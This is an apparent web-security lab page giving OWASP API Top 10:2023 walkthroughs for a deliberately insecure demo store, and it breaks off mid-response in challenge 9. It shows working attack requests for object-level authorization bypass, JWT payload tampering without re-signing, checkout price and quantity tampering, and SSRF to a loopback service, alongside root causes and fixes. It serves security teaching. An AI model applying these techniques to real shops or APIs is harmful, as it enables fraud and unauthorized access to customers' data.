# Security Challenges

OWASP API SECURITY TOP 10:2023

Select a challenge, investigate its objective and reveal the technical walkthrough when needed.

## API01:2023 — Broken Object Level Authorization

Challenge 1 of 10

**Incorrect object-level authorization**

### Challenge Objective

The store allows customers to view their order history and purchase details.

**Is it possible to access orders belonging to other customers without authorization?**

### Technical walkthrough

Reveal the complete lab procedure: HTTP requests, API responses, expected results, root cause and remediation.

#### Step-by-step exploitation

##### Step 1. Authenticate as Alice

Sign in to the store using Alice's demo credentials. Keep the access_token returned by the API for subsequent requests.

**Request**

```text
POST /api/v1/auth/login HTTP/1.1
Content-Type: application/json

{
  "email": "alice@tech-store.com",
  "password": "AliceDemo!2026"
}
```

**Response**

```text
{
  "access_token": "<ALICE_TOKEN>",
  "token_type": "Bearer",
  "expires_in": 3600,
  "user": {
    "id": 101,
    "email": "alice@tech-store.com",
    "display_name": "Alice Morgan",
    "role": "customer"
  }
}
```

**Expected result:** Alice receives a valid JWT. Her user.id is 101. The displayed token is a placeholder because its value is generated dynamically.

##### Step 2. List Alice's orders

Retrieve Alice's order history using the same endpoint as the storefront.

**Request**

```text
GET /api/v1/orders HTTP/1.1
Authorization: Bearer <ALICE_TOKEN>
```

**Response**

```text
{
  "orders": [
    {
      "id": 5001,
      "status": "confirmed",
      "total": "29.00",
      "created_at": "2026-01-01T00:00:00Z"
    }
  ]
}
```

**Expected result:** With the initial lab data, Alice's order history contains order 5001.

##### Step 3. View the details of your own order

Open order 5001 from Alice's order history to establish the legitimate behavior of the order-detail endpoint.

**Request**

```text
GET /api/v1/orders/5001 HTTP/1.1
Authorization: Bearer <ALICE_TOKEN>
```

**Response**

```text
{
  "order": {
    "id": 5001,
    "customer_id": 101,
    "status": "confirmed",
    "total": "29.00",
    "created_at": "2026-01-01T00:00:00Z",
    "items": [
      {
        "id": 1,
        "product_id": 1002,
        "quantity": 1,
        "name": "Wireless Mouse",
        "price": "29.00"
      }
    ]
  }
}
```

**Expected result:** Order 5001 belongs to customer 101, matching the authenticated user.

##### Step 4. Access another customer's order

Keep Alice's JWT unchanged and modify only the order identifier, from 5001 to 5002. Check whether a consecutive order exists and who owns it.

**Request**

```text
GET /api/v1/orders/5002 HTTP/1.1
Authorization: Bearer <ALICE_TOKEN>
```

**Response**

```text
{
  "order": {
    "id": 5002,
    "customer_id": 102,
    "status": "confirmed",
    "total": "229.00",
    "created_at": "2026-01-01T00:00:00Z",
    "items": [
      {
        "id": 2,
        "product_id": 1003,
        "quantity": 1,
        "name": "27-inch Monitor",
        "price": "229.00"
      }
    ]
  }
}
```

**Expected result:** Order 5002 belongs to customer 102, but the server returns its details to user 101. This demonstrates BOLA.

#### Root cause

The server authenticates the caller when returning order details, but the database lookup uses only the order id and fails to compare it with the authenticated user's customer_id.

#### Remediation

Enforce object-level authorization on every order lookup: match both the requested order id and authenticated customer_id; return HTTP 403 or 404 when the customer does not own the order or lacks access.

#### Verification after fix

With Alice's JWT, GET /api/v1/orders/5002 must return HTTP 403 or 404, while GET /api/v1/orders/5001 must still return her own order.

Instructions are based on the repository’s HTTP smoke tests and seeded laboratory data. Run only in an isolated environment; modified state can be restored with Reset Lab Data.

---

## API02:2023 — Broken Authentication

Challenge 2 of 10

**Incorrect authentication**

### Challenge Objective

The development team incorrectly validates JWTs in GET /api/v1/orders, the endpoint Alice uses to view her order history.

**Is it possible for Alice to exploit this validation flaw to impersonate another customer and access their orders?**

### Technical walkthrough

Reveal the complete lab procedure: HTTP requests, API responses, expected results, root cause and remediation.

#### Step-by-step exploitation

##### Step 1. Obtain Alice's JWT

Sign in with Alice's demo credentials and keep the real JWT returned in access_token. The illustrative tokens in Step 3 are not substitutes for the newly issued token.

**Request**

```text
POST /api/v1/auth/login HTTP/1.1
Content-Type: application/json

{
  "email": "alice@tech-store.com",
  "password": "AliceDemo!2026"
}
```

**Response**

```text
{
  "access_token": "<ALICE_TOKEN>",
  "token_type": "Bearer",
  "expires_in": 3600,
  "user": {
    "id": 101,
    "email": "alice@tech-store.com",
    "display_name": "Alice Morgan",
    "role": "customer"
  }
}
```

**Expected result:** A signed JWT is issued for customer 101.

##### Step 2. Read the legitimate order history

With Alice's JWT unchanged, query the orders endpoint used by the storefront.

**Request**

```text
GET /api/v1/orders HTTP/1.1
Authorization: Bearer <ALICE_TOKEN>
```

**Response**

```text
{
  "orders": [
    {
      "id": 5001,
      "status": "confirmed",
      "total": "29.00",
      "created_at": "2026-01-01T00:00:00Z"
    }
  ]
}
```

**Expected result:** Alice's order history includes order 5001 in the reset lab.

##### Step 3. Decode, modify and re-encode the JWT

Open the Step 2 request in Burp Suite Repeater and inspect the JWT using JWT Editor. Optionally use https://jwt.io/ to inspect its structure; never share real tokens or private keys. In the JWT editor, change only sub from "101" to "102", retain the other claims and apply the modified encoded token to the request. Do NOT use Sign or generate a new signature. If the extension changes the original signature, manually rebuild ORIGINAL_HEADER.BASE64URL(MODIFIED_PAYLOAD).ORIGINAL_SIGNATURE using the re-encoded middle segment without Base64URL padding. Confirm that only the middle JWT segment changed in the HTTP request. The complete JWT strings below use a fictional signing key and are illustrative, not valid store tokens; use the newly issued JWT from the lab.

**Request**

```text
ILLUSTRATIVE EXAMPLE — DO NOT SEND TO THE STORE

Original JWT:
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMDEiLCJyb2xlIjoiY3VzdG9tZXIiLCJpc3MiOiJzdXBlci1pbnNlY3VyZS10ZWNoLXN0b3JlIiwiYXVkIjoidGVjaC1zdG9yZS1hcGkiLCJpYXQiOjE3OTU4OTI0MDAsImV4cCI6MTc5NTg5NjAwMH0.kKwEY3yemlQqX5q3M38-rE26q8E71P5VxO-hjR6PfMg

Decoded header:
{
  "alg": "HS256",
  "typ": "JWT"
}

Original decoded payload:
{
  "sub": "101",
  "role": "customer",
  "iss": "super-insecure-tech-store",
  "aud": "tech-store-api",
  "iat": 1795892400,
  "exp": 1795896000
}

Modified payload:
{
  "sub": "102",
  "role": "customer",
  "iss": "super-insecure-tech-store",
  "aud": "tech-store-api",
  "iat": 1795892400,
  "exp": 1795896000
}

Re-encoded JWT with the ORIGINAL SIGNATURE (do not re-sign):
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMDIiLCJyb2xlIjoiY3VzdG9tZXIiLCJpc3MiOiJzdXBlci1pbnNlY3VyZS10ZWNoLXN0b3JlIiwiYXVkIjoidGVjaC1zdG9yZS1hcGkiLCJpYXQiOjE3OTU4OTI0MDAsImV4cCI6MTc5NTg5NjAwMH0.kKwEY3yemlQqX5q3M38-rE26q8E71P5VxO-hjR6PfMg

For the lab, replace Authorization: Bearer <ALICE_TOKEN> in the request
with Authorization: Bearer <MODIFIED_JWT> built from the real issued token.
```

**Expected result:** The test JWT contains sub=102 and preserves the first and third segments of Alice's original token. Because the payload changed, the original signature is no longer valid. The illustrated JWT may have expired and must not be used to test the API.

##### Step 4. Request orders with the tampered token

Send the modified JWT to the order-history endpoint used by the storefront.

**Request**

```text
GET /api/v1/orders HTTP/1.1
Authorization: Bearer <MODIFIED_JWT>
```

**Response**

```text
{
  "orders": [
    {
      "id": 5002,
      "status": "confirmed",
      "total": "229.00",
      "created_at": "2026-01-01T00:00:00Z"
    }
  ]
}
```

**Expected result:** The API responds with HTTP 200 and returns Bob's order 5002 despite the invalid JWT signature.

##### Step 5. Compare against a protected endpoint

Send exactly the same modified JWT to the account endpoint to compare JWT signature validation.

**Request**

```text
GET /api/v1/account HTTP/1.1
Authorization: Bearer <MODIFIED_JWT>
```

**Response**

```text
{
  "error": "Unauthorized"
}
```

**Expected result:** The API responds with HTTP 401. This contrast confirms that JWT signature verification is missing only from the order-history endpoint.

#### Root cause

The actual GET /api/v1/orders handler decodes JWT claims without verifying the token signature, so it trusts a forged sub. Other endpoints, including /api/v1/account, verify the signature correctly.

#### Remediation

Use the same cryptographic JWT verifier across GET /api/v1/orders and every protected endpoint, validating signature, issuer, audience and token expiration.

#### Verification after fix

A JWT with a modified payload and invalid signature must return HTTP 401 from GET /api/v1/orders. A valid JWT for Alice must still return only her own orders.

Instructions are based on the repository’s HTTP smoke tests and seeded laboratory data. Run only in an isolated environment; modified state can be restored with Reset Lab Data.

---

## API03:2023 — Broken Object Property Level Authorization

Challenge 3 of 10

**Incorrect object property-level authorization**

### Challenge Objective

Alice is checking out in Super Insecure Tech Store. Although the store defines product prices, the checkout process incorrectly validates properties supplied by the customer.

**Is it possible for Alice to change a product price during checkout and complete a purchase for less than the listed amount?**

### Technical walkthrough

Reveal the complete lab procedure: HTTP requests, API responses, expected results, root cause and remediation.

#### Step-by-step exploitation

##### Step 1. Inspect Alice's cart

Sign in as Alice and inspect her shopping cart. In the initial lab state, it contains one USB-C Hub (product 1001) priced at USD 39.00. The response shows the complete cart object in the initial state.

**Request**

```text
GET /api/v1/cart HTTP/1.1
Authorization: Bearer <ALICE_TOKEN>
```

**Response**

```text
{
  "cart": {
    "items": [
      {
        "id": 8001,
        "product_id": 1001,
        "name": "USB-C Hub",
        "quantity": 1,
        "stock": 15,
        "is_limited_edition": 0,
        "max_per_customer": null,
        "price": "39.00"
      }
    ],
    "total": "39.00"
  }
}
```

**Expected result:** The cart belongs to Alice and contains product 1001 with quantity 1, unit price 39.00 and total USD 39.00.

##### Step 2. Intercept the checkout request

Select Alice's payment method and capture the checkout request with Burp Suite. In the reset lab, the demo payment method ID is 1; confirm it in the UI or via GET /api/v1/account/payment-methods before submitting a purchase. Send this request to Repeater without completing checkout in the browser. If your cart contains different items, use their actual IDs and quantities.

**Request**

```text
POST /api/v1/cart/checkout HTTP/1.1
Authorization: Bearer <ALICE_TOKEN>
Content-Type: application/json

{
  "payment_method_id": 1,
  "items": [
    {
      "product_id": 1001,
      "quantity": 1
    }
  ]
}
```

**Expected result:** The legitimate request specifies only product and quantity; the client should not be authorized to set the price. The purchase is not confirmed until the request is sent.

##### Step 3. Tamper with the price during checkout

In Burp Suite Repeater, add only price: 0.01 to the checkout item without changing product_id or quantity. Send the request once: a successful checkout records an order, reduces stock and empties the cart. Order 5003 is the expected ID with reset data; otherwise use the order_id returned by your response.

**Request**

```text
POST /api/v1/cart/checkout HTTP/1.1
Authorization: Bearer <ALICE_TOKEN>
Content-Type: application/json

{
  "payment_method_id": 1,
  "items": [
    {
      "product_id": 1001,
      "quantity": 1,
      "price": 0.01
    }
  ]
}
```

**Response**

```text
{
  "order_id": 5003,
  "status": "confirmed",
  "items": [
    {
      "product_id": 1001,
      "name": "USB-C Hub",
      "quantity": 1,
      "price": "0.01",
      "subtotal": "0.01"
    }
  ],
  "total": "0.01",
  "payment": {
    "brand": "Visa",
    "last4": "4242",
    "status": "simulated"
  }
}
```

**Expected result:** HTTP 201. The API trusts Alice's supplied price and confirms an order for USD 0.01 instead of the legitimate USD 39.00.

##### Step 4. Verify the stored order

Retrieve the confirmed order using the order_id from the previous step. The creation date is dynamic; <CREATED_AT> represents the ISO 8601 value returned by the server. Order and line-item IDs can vary if purchases already exist in the database.

**Request**

```text
GET /api/v1/orders/5003 HTTP/1.1
Authorization: Bearer <ALICE_TOKEN>
```

**Response**

```text
{
  "order": {
    "id": 5003,
    "customer_id": 101,
    "status": "confirmed",
    "total": "0.01",
    "created_at": "<CREATED_AT>",
    "items": [
      {
        "id": 3,
        "product_id": 1001,
        "quantity": 1,
        "name": "USB-C Hub",
        "price": "0.01"
      }
    ]
  }
}
```

**Expected result:** The server returns Alice's order with the item priced at 0.01, confirming that the tampered amount was persisted in the database, not merely reflected in the checkout response.

#### Root cause

POST /api/v1/cart/checkout accepts the client-supplied price property inside items and uses it to calculate and store the order total. The customer can control a sensitive property that should be set exclusively by the server.

#### Remediation

Reject unexpected properties in the checkout request schema and calculate prices and totals exclusively from trusted server-side product data. Never accept a client-supplied unit price.

#### Verification after fix

When price: 0.01 is supplied, checkout must either reject the property or ignore it and calculate USD 39.00 for product 1001. A legitimate checkout without the property must continue to work.

Instructions are based on the repository’s HTTP smoke tests and seeded laboratory data. Run only in an isolated environment; modified state can be restored with Reset Lab Data.

---

## API04:2023 — Unrestricted Resource Consumption

Challenge 4 of 10

**Unrestricted resource consumption**

### Challenge Objective

The store lets customers search its product catalog.

**Is it possible to cause excessive resource consumption through the product search feature?**

### Technical walkthrough

Reveal the complete lab procedure: HTTP requests, API responses, expected results, root cause and remediation.

#### Step-by-step exploitation

##### Step 1. Authenticate and establish the resource baseline

Sign in as Shop Admin. Open /monitor in the admin interface and observe CPU, RAM and latency before generating additional traffic. The metrics are live and vary by host.

**Request**

```text
POST /api/v1/auth/login HTTP/1.1
Content-Type: application/json

{"email":"admin@tech-store.com","password":"AdminDemo!2026"}

GET /api/v1/admin/monitor/metrics HTTP/1.1
Authorization: Bearer <ADMIN_TOKEN>
```

**Response**

```text
HTTP/1.1 200 OK
Content-Type: application/json

{"cpu":2.5,"ram":48.2,"latency":7}
```

**Expected result:** HTTP 200 with numeric cpu, ram and latency readings (illustrative numbers shown). Record the actual baseline values; do not treat these example measurements as guarantees.

##### Step 2. Measure a normal catalog request

Request the default-sized catalog page in Burp Repeater. Record response duration and size and compare them with the monitor readings.

**Request**

```text
GET /api/v1/products?limit=10 HTTP/1.1
```

**Response**

```text
HTTP/1.1 200 OK
Content-Type: application/json

{"status":200,"total":40000,"limit":10,"offset":0,"has_more":true,"diagnostics":{"latency_ms":1}}
```

**Expected result:** HTTP 200 with 10 products and total 40000 in the reset lab. The JSON excerpt omits product records; latency_ms is illustrative. Note elapsed time and bytes before expanding the request.

##### Step 3. Increase the allowed response size

Change only the pagination limit in the same request from 10 to 1000; do not simultaneously increase concurrency. Compare results to the baseline.

**Request**

```text
GET /api/v1/products?limit=1000 HTTP/1.1
```

**Response**

```text
HTTP/1.1 200 OK
Content-Type: application/json

{"status":200,"total":40000,"limit":1000,"offset":0,"has_more":true,"diagnostics":{"latency_ms":5}}
```

**Expected result:** HTTP 200 with 1000 product records. The excerpt omits products and shows an illustrative latency. The larger response documents unbounded client-controlled page size, not necessarily resource exhaustion.

##### Step 4. Observe the search workload and compare metrics

Run a product search with a large page size, then optionally repeat it in a small batch of up to four parallel requests. Compare actual response time, bytes, CPU, RAM and latency before/during/after the batch. Stop after capturing sufficient evidence.

**Request**

```text
GET /api/v1/products/search?q=keyboard&limit=1000 HTTP/1.1

GET /api/v1/admin/monitor/metrics HTTP/1.1
Authorization: Bearer <ADMIN_TOKEN>
```

**Expected result:** Search responds HTTP 200, and monitoring shows the actual cost of the requests. Report any observed change; increased resource usage or slowdown is environment-dependent and must not be invented.

#### Root cause

Catalog listing and search accept very large client-supplied page sizes and search workloads without a strict server-enforced resource budget.

#### Remediation

Enforce a maximum page size, query cost and execution time budgets, appropriate request throttling and resource monitoring.

#### Verification after fix

A request above the page-size cap must be rejected (e.g., HTTP 422) or bounded to an explicit documented maximum. Controlled repeated search requests must remain within defined resource and rate limits.

Instructions are based on the repository’s HTTP smoke tests and seeded laboratory data. Run only in an isolated environment; modified state can be restored with Reset Lab Data.

---

## API05:2023 — Broken Function Level Authorization

Challenge 5 of 10

**Incorrect function-level authorization**

### Challenge Objective

Only administrators are supposed to manage store product inventory.

**Is it possible for a customer to change product stock without administrator permissions?**

### Technical walkthrough

Reveal the complete lab procedure: HTTP requests, API responses, expected results, root cause and remediation.

#### Step-by-step exploitation

##### Step 1. Read the product and establish its original stock

Sign in as Alice to obtain <ALICE_TOKEN>. Retrieve product 1000 and record the current stock; the reset database starts with stock 20.

**Request**

```text
GET /api/v1/products/1000 HTTP/1.1
```

**Response**

```text
HTTP/1.1 200 OK
Content-Type: application/json

{"product":{"id":1000,"name":"Mechanical Keyboard","stock":20,"price":"89.00"}}
```

**Expected result:** HTTP 200. Product 1000 has stock 20 immediately after Reset Lab Data; the response excerpt shows the relevant fields only.

##### Step 2. Identify the privileged inventory operation

Sign in as Shop Admin and navigate to Products Management. Capture the request the editor uses to update stock and send it to Burp Repeater, without committing the admin change. Compare the role required for product management with Alice’s customer role.

**Request**

```text
PATCH /api/v1/products/1000 HTTP/1.1
Authorization: Bearer <ADMIN_TOKEN>
Content-Type: application/json

{"stock":50}
```

**Expected result:** The management UI uses PATCH /api/v1/products/1000 to edit inventory. The example illustrates a legitimate administrator request; do not send it before reproducing the customer-only bypass.

##### Step 3. Repeat the administrative operation with Alice’s JWT

Keep the same HTTP method, path and JSON body but replace the Authorization value with Alice’s unmodified customer token.

**Request**

```text
PATCH /api/v1/products/1000 HTTP/1.1
Authorization: Bearer <ALICE_TOKEN>
Content-Type: application/json

{"stock":50}
```

**Response**

```text
HTTP/1.1 200 OK
Content-Type: application/json

{"product":{"id":1000,"name":"Mechanical Keyboard","stock":50,"price":"89.00"}}
```

**Expected result:** HTTP 200 instead of HTTP 403. The product-update endpoint checks for a valid login but does not enforce the administrator role.

##### Step 4. Verify the unauthorized inventory change

Retrieve the product without privileged credentials and compare its stock to the baseline from Step 1.

**Request**

```text
GET /api/v1/products/1000 HTTP/1.1
```

**Response**

```text
HTTP/1.1 200 OK
Content-Type: application/json

{"product":{"id":1000,"name":"Mechanical Keyboard","stock":50,"price":"89.00"}}
```

**Expected result:** The persisted stock changes from 20 to 50 despite the update coming from a customer. The examples show relevant response fields only.

#### Root cause

The product PATCH handler validates the JWT but passes authenticated customer identities to the inventory-update operation without an administrator role check.

#### Remediation

Enforce function-level authorization in the API handler and operation layer; reject non-administrators before applying any database update.

#### Verification after fix

Using Alice’s JWT, PATCH /api/v1/products/1000 with {"stock":50} must return HTTP 403, and a subsequent GET must show the stock unchanged. A real Shop Admin must still be able to update inventory.

Instructions are based on the repository’s HTTP smoke tests and seeded laboratory data. Run only in an isolated environment; modified state can be restored with Reset Lab Data.

---

## API06:2023 — Unrestricted Access to Sensitive Business Flows

Challenge 6 of 10

**Unrestricted access to sensitive business flows**

### Challenge Objective

The store offers a limited-edition product restricted to one unit per customer.

**Is it possible to purchase more units than the permitted limit?**

### Technical walkthrough

Reveal the complete lab procedure: HTTP requests, API responses, expected results, root cause and remediation.

#### Step-by-step exploitation

##### Step 1. Confirm the purchase restriction

Sign in as Alice and retrieve product 1006 (Limited Edition Keyboard). Before repeating the test, use Reset Lab Data if Alice already purchased this item. The initial database has 5 units in stock and a limit of one unit per customer.

**Request**

```text
GET /api/v1/products/1006 HTTP/1.1
```

**Response**

```text
{
  "product": {
    "id": 1006,
    "name": "Limited Edition Keyboard",
    "description": "Limited to one per customer",
    "price": "149.00",
    "stock": 5,
    "is_limited_edition": 1,
    "max_per_customer": 1
  }
}
```

**Expected result:** HTTP 200. The product is limited edition and max_per_customer equals 1. The sample response displays the relevant fields; the API may also return image_path.

##### Step 2. Verify cart enforcement and prepare checkout

With Alice's cart empty, attempt to add 2 units and observe that the backend enforces the limit. Then add only 1 unit, open the cart and select her payment method. If the cart contains a preloaded USB-C Hub, remove it first to isolate product 1006.

**Request**

```text
POST /api/v1/cart/items HTTP/1.1
Authorization: Bearer <ALICE_TOKEN>
Content-Type: application/json

{
  "product_id": 1006,
  "quantity": 2
}

HTTP/1.1 422 Unprocessable Content

{
  "error": "Limited edition purchase limit"
}

POST /api/v1/cart/items HTTP/1.1
Authorization: Bearer <ALICE_TOKEN>
Content-Type: application/json

{
  "product_id": 1006,
  "quantity": 1
}
```

**Expected result:** Adding quantity: 2 returns HTTP 422. Adding quantity: 1 returns HTTP 200 and leaves one unit in the cart. No purchase has been completed yet.

##### Step 3. Tamper with quantity during checkout

In the cart, select the payment method and capture the confirmation request with Burp Suite Intercept enabled. The legitimate request contains quantity: 1. Send it to Repeater and change only items[0].quantity to 2. Do not complete the legitimate checkout first: it would confirm the order, reduce stock and empty the cart. Payment method ID 1 belongs to Alice in the reset data; if it differs, query GET /api/v1/account/payment-methods.

**Request**

```text
POST /api/v1/cart/checkout HTTP/1.1
Authorization: Bearer <ALICE_TOKEN>
Content-Type: application/json

{
  "payment_method_id": 1,
  "items": [
    {
      "product_id": 1006,
      "quantity": 2
    }
  ]
}
```

**Response**

```text
{
  "order_id": 5003,
  "status": "confirmed",
  "items": [
    {
      "product_id": 1006,
      "name": "Limited Edition Keyboard",
      "quantity": 2,
      "price": "149.00",
      "subtotal": "298.00"
    }
  ],
  "total": "298.00",
  "payment": {
    "brand": "Visa",
    "last4": "4242",
    "status": "simulated"
  }
}
```

**Expected result:** HTTP 201. With reset data, order 5003 records two units for USD 298.00. The order_id may differ. The limit was checked using quantity 1 stored in the cart, but the order used quantity 2 from the request body.

##### Step 4. Verify the exceeded purchase limit

Using Alice's original JWT, query the limited-edition purchase counter. Compare the purchased quantity against max_per_customer from Step 1. You can also query GET /api/v1/orders/<ORDER_ID> with the ID returned by checkout.

**Request**

```text
GET /api/v1/account/limited-purchases HTTP/1.1
Authorization: Bearer <ALICE_TOKEN>
```

**Response**

```text
{
  "purchases": [
    {
      "product_id": 1006,
      "purchased": 2
    }
  ]
}
```

**Expected result:** HTTP 200. purchased: 2 confirms that Alice acquired two units of product 1006 despite the commercial limit of one per customer.

#### Root cause

Checkout checks the per-customer purchase limit against the quantity stored in the SQLite cart, but then uses items[].quantity from the request body to create the order and reduce stock. For limited-edition items, the modified quantity is checked only against stock and generic limits, without rechecking max_per_customer against the effective quantity.

#### Remediation

Use only server-authorized cart quantities, or revalidate the effective client-supplied quantity against purchase history and max_per_customer within the checkout transaction. Preserve stock checks and cart locking. Do not trust other sensitive properties such as price (API03).

#### Verification after fix

Checkout must return HTTP 409 or 422 when a quantity would exceed max_per_customer. It must not create an order or reduce stock. A legitimate single-unit purchase must still succeed.

Instructions are based on the repository’s HTTP smoke tests and seeded laboratory data. Run only in an isolated environment; modified state can be restored with Reset Lab Data.

---

## API07:2023 — Server Side Request Forgery

Challenge 7 of 10

**Server-side request forgery**

### Challenge Objective

The store allows administrators to import product images from external URLs.

**Is it possible to use this feature to access internal services on the server?**

### Technical walkthrough

Reveal the complete lab procedure: HTTP requests, API responses, expected results, root cause and remediation.

#### Step-by-step exploitation

##### Step 1. Authenticate as administrator and locate image import

Sign in as Shop Admin and open the product image-import feature for product 1000. Observe the HTTP POST used to fetch an external image URL; the request must contain the administrator JWT.

**Request**

```text
POST /api/v1/auth/login HTTP/1.1
Content-Type: application/json

{"email":"admin@tech-store.com","password":"AdminDemo!2026"}
```

**Response**

```text
HTTP/1.1 200 OK
Content-Type: application/json

{"access_token":"<ADMIN_TOKEN>","token_type":"Bearer","expires_in":3600}
```

**Expected result:** HTTP 200 and a JWT for Shop Admin. The response excerpt omits the user object; use the actual returned token in Burp Repeater.

##### Step 2. Request the internal portal through the importer

Modify the URL field of the image-import POST to the container’s loopback HTTP service. Do not attempt to access resources outside the isolated lab.

**Request**

```text
POST /api/v1/products/1000/image/import HTTP/1.1
Authorization: Bearer <ADMIN_TOKEN>
Content-Type: application/json

{"url":"http://127.0.0.1:80/"}
```

**Response**

```text
HTTP/1.1 200 OK
Content-Type: application/json

{"status":200,"upstream_status":200,"preview":"<!doctype html>...Super Insecure Tech Store Internal Portal...<a href=\"/staff\">Staff directory</a>...","image_saved":false}
```

**Expected result:** HTTP 200. The preview reveals the internal portal homepage and a link to /staff. The response excerpt shortens the returned HTML; no image is saved.

##### Step 3. Retrieve the internal staff directory

Use the /staff path discovered in the previous response with the same import endpoint and administrator token.

**Request**

```text
POST /api/v1/products/1000/image/import HTTP/1.1
Authorization: Bearer <ADMIN_TOKEN>
Content-Type: application/json

{"url":"http://127.0.0.1:80/staff"}
```

**Response**

```text
HTTP/1.1 200 OK
Content-Type: application/json

{"status":200,"upstream_status":200,"preview":"{\"organization\":\"Super Insecure Tech Store\",\"department\":\"Internal Operations\",\"employees\":[{\"name\":\"Emily Carter\",\"email\":\"emily.carter@tech-store.com\"},...] }","image_saved":false}
```

**Expected result:** The preview contains a JSON staff directory with four fictional employees, not an image. The example excerpt shows one employee; the actual preview also contains IDs, departments and additional employees.

##### Step 4. Confirm server-side access to an internal resource

Compare the requested internal URL with the host-visible ports. The target listens on container loopback port 80 and is not exposed as a direct public route; the backend fetches it on behalf of the browser.

**Request**

```text
GET /staff HTTP/1.1
Host: 10.10.10.10:8090
```

**Response**

```text
HTTP/1.1 200 OK
Content-Type: text/html

<!doctype html>...Super Insecure Tech Store...
```

**Expected result:** Direct GET /staff on the public storefront is handled by the React SPA, not by the internal staff-directory service. By contrast, the image importer returned the internal JSON. This demonstrates SSRF.

#### Root cause

The image importer fetches arbitrary caller-supplied HTTP/HTTPS URLs without excluding loopback/private network destinations, then returns the fetched non-image content in its preview.

#### Remediation

Allowlist approved image origins, block loopback/private/link-local destinations, revalidate DNS and redirect targets, and apply outbound network egress controls.

#### Verification after fix

POST /api/v1/products/1000/image/import with either http://127.0.0.1:80/ or http://127.0.0.1:80/staff must reject the destination. The preview must not contain internal HTML or employee JSON.

Instructions are based on the repository’s HTTP smoke tests and seeded laboratory data. Run only in an isolated environment; modified state can be restored with Reset Lab Data.

---

## API08:2023 — Security Misconfiguration

Challenge 8 of 10

**Security misconfiguration**

### Challenge Objective

The store lets customers view their order details.

**Is it possible to trigger an error that reveals internal application information?**

### Technical walkthrough

Reveal the complete lab procedure: HTTP requests, API responses, expected results, root cause and remediation.

#### Step-by-step exploitation

##### Step 1. Authenticate as Alice

Sign in using Alice’s demo account and copy the current access_token. This token is required: the vulnerable endpoint is not accessible without authentication.

**Request**

```text
POST /api/v1/auth/login HTTP/1.1
Content-Type: application/json

{"email":"alice@tech-store.com","password":"AliceDemo!2026"}
```

**Response**

```text
HTTP/1.1 200 OK
Content-Type: application/json

{"access_token":"<ALICE_TOKEN>","token_type":"Bearer","expires_in":3600}
```

**Expected result:** Alice receives a valid JWT. The response excerpt omits the user object and replaces the actual dynamic JWT with a placeholder.

##### Step 2. Confirm legitimate order-detail behavior

With Alice’s JWT, request a real order ID before modifying the input. In the initial data order 5001 belongs to Alice.

**Request**

```text
GET /api/v1/orders/5001 HTTP/1.1
Authorization: Bearer <ALICE_TOKEN>
```

**Response**

```text
HTTP/1.1 200 OK
Content-Type: application/json

{"order":{"id":5001,"customer_id":101,"status":"confirmed","total":"29.00"}}
```

**Expected result:** HTTP 200 and Alice’s order details. The excerpt omits the creation timestamp and items array; this is the normal baseline.

##### Step 3. Trigger verbose error diagnostics with a simple ID

In Burp Repeater, replace only the numeric order identifier with abc; keep Alice’s JWT unchanged.

**Request**

```text
GET /api/v1/orders/abc HTTP/1.1
Authorization: Bearer <ALICE_TOKEN>
```

**Response**

```text
HTTP/1.1 500 Internal Server Error
Content-Type: application/json

{"error":"Database query failed","detail":"<DATABASE_EXCEPTION>","stack":"<RUNTIME_STACK_TRACE>","query":"SELECT id,customer_id,total_cents FROM orders WHERE id = ? AND (","source":"apps/api/src/api8.ts","parameter":"abc"}
```

**Expected result:** HTTP 500 rather than a minimal 400. The response includes a database exception, SQL text, stack trace and internal path. The detail and stack placeholders stand for environment-dependent strings.

##### Step 4. Confirm the information disclosure

Inspect each returned JSON field and identify database table/column names from query, internal source filename from source, and server execution details from stack. This is verbose error disclosure; it does not demonstrate SQL injection.

**Request**

```text
GET /api/v1/orders/abc HTTP/1.1
Authorization: Bearer <ALICE_TOKEN>
```

**Expected result:** The same malformed request reproducibly exposes internal diagnostics to an ordinary authenticated customer. The client should not receive SQL, stack traces or source paths.

#### Root cause

When an authenticated caller supplies an invalid order ID, the intentionally vulnerable handler executes an invalid database query and serializes the resulting exception, SQL and stack trace into the HTTP response.

#### Remediation

Validate order IDs at the API boundary and return generic HTTP 400 errors. Log technical exception details internally without exposing query strings, stack traces or source code paths to clients.

#### Verification after fix

GET /api/v1/orders/abc with a valid Alice JWT must return HTTP 400 and a minimal body such as {"error":"Invalid order ID"}, with no query, stack, source or detail fields. Valid IDs must still work.

Instructions are based on the repository’s HTTP smoke tests and seeded laboratory data. Run only in an isolated environment; modified state can be restored with Reset Lab Data.

---

## API09:2023 — Improper Inventory Management

Challenge 9 of 10

**Improper API inventory management**

### Challenge Objective

The store provides a documented API for customers to access their orders.

**Is it possible to discover a hidden endpoint that exposes orders without authentication?**

### Technical walkthrough

Reveal the complete lab procedure: HTTP requests, API responses, expected results, root cause and remediation.

#### Step-by-step exploitation

##### Step 1. Discover the alternative orders API in JavaScript

Open /shop, press F12, and locate the main bundle under Sources > /assets/ (index-<hash>.js). Pretty-print it or use a JavaScript Beautifier. Search for the general keyword orders, then inspect the discovered API references; do not search for a path you have not yet learned.

**Request**

```text
JavaScript source search: orders
```

**Response**

```text
orders: "/api/v1/orders",
ordersV2: "/api/v2/orders-test"
```

**Expected result:** The bundle references both the supported /api/v1/orders route and the undocumented /api/v2/orders-test route. The snippet represents the relevant source reference; bundling may rename local variables.

##### Step 2. Confirm the documented endpoint requires authentication

In Burp Repeater, call the primary orders API without an Authorization header.

**Request**

```text
GET /api/v1/orders HTTP/1.1
Host: 10.10.10.10:8090
```

**Response**

```text
HTTP/1.1 401 Unauthorized
Content-Type: application/json

{"error":"Unauthorized"}
```

**Expected result:** HTTP 401. The supported customer order-history API requires a token.

##### Step 3. Call the undocumented version without a token

Change the path to the v2 endpoint found in JavaScript. Do not include Authorization or a session cookie.

**Request**

```text
GET /api/v2/orders-test HTTP/1.1
Host: 10.10.10.10:8090
```

**Response**

```text
HTTP/1.1 200 OK
Content-Type: application/json

